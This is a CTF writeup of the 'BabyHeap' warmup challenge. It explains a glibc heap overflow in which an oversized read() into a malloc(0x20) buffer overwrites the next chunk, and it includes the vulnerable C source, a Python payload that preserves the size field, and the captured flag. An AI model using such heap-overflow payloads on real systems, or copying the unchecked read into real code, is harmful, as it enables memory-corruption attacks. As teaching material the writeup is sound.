---
title: "Heap overflow into the next chunk | BSides Algiers 2k26 BabyHeap writeup"
summary: "An intro heap overflow challenge that reads 0x100 bytes into a malloc(0x20) buffer. A record of writing the chunk size field back with its original value while overwriting the next chunk's username with admin."
comment: "Forget to write the size field back with its original value and it crashes right there. With heaps, it's all about writing carefully without breaking the neighbors."
---

A writeup of "BabyHeap", a warmup / pwn challenge from BSides Algiers 2k26 CTF. We overflow one heap chunk to overwrite the chunk next to it.

> Write a short bio. Only admin gets the flag.

- Target: `nc warmup-baby-heap.challenges.bsides.shellmates.club 12003`
- Files: `chall` (x86-64 ELF), `main.c`, `Dockerfile`
- Flag: `shellmates{h34p_chunks_l1v3_n3xt_d00r_t00}`

## First look

```c
struct account {
    char user[16];
};

int main(void) {
    ...
    char *bio = malloc(0x20);
    struct account *acc = malloc(sizeof(struct account));
    strcpy(acc->user, "guest");

    printf("Bio: ");
    read(0, bio, 0x100);                   // reads 0x100 bytes into a 0x20 buffer

    printf("Logged in as: %s\n", acc->user);
    if (strcmp(acc->user, "admin") == 0)
        win();                             // prints flag.txt
    puts("Admins only.");
    return 0;
}
```

It is built with `gcc main.c -o chall` (all default protections on). But this challenge does not touch the stack or any addresses, so they do not matter.

## The bug

A heap overflow. `bio` and `acc` are allocated by back-to-back `malloc` calls, so they sit next to each other on the heap. We can read 0x100 bytes into `bio`, so we can write all the way into `acc->user`.

## Attack

1. Think about the heap layout. glibc `malloc` puts 16 bytes of metadata (prev_size and size) before the user area. A `malloc(0x20)` chunk is 0x30 bytes in total.

   ```
   bio - 0x10   | prev_size | size = 0x31 |   ← start of the bio chunk
   bio          | user area, 0x20 bytes                 |
   bio + 0x20   | prev_size | size = 0x21 |   ← start of the acc chunk
   bio + 0x30   | acc->user (16 bytes)                  |
   ```

   The 8 bytes at `bio + 0x20` (the next chunk's prev_size field) may be used as part of `bio`'s user area while `bio` is in use. So the "user area" is really 0x28 bytes. After it comes the size field of `acc` (8 bytes), and then `acc->user`.

   The distance from `bio` to `acc->user` is **0x30**.

2. The payload.

   ```python
   payload = b"A" * 0x28 + struct.pack("<Q", 0x21) + b"admin\x00"
   ```

   - `A` × 0x28: fills the `bio` area
   - `0x21`: writes the `acc` chunk's size field back with its original value
   - `admin\0`: overwrites `acc->user`

3. `strcmp(acc->user, "admin") == 0` holds, and `win()` prints the flag.

Nothing is `free`d after this, so it would still work if the size field were broken. But if we write it back, the same trick also works in challenges where `free` or `malloc` runs later.

## Result

```
Bio: Logged in as: admin
shellmates{h34p_chunks_l1v3_n3xt_d00r_t00}
```

## Takeaways

- "Overwrite the neighbor" works on the heap just like on the stack. The difference is that metadata (the size field) sits in between.
- The chunk size for `malloc(n)` is "n + 8 rounded up to a multiple of 16 (minimum 0x20)". `malloc(0x20)` → 0x30, `malloc(16)` → 0x20.
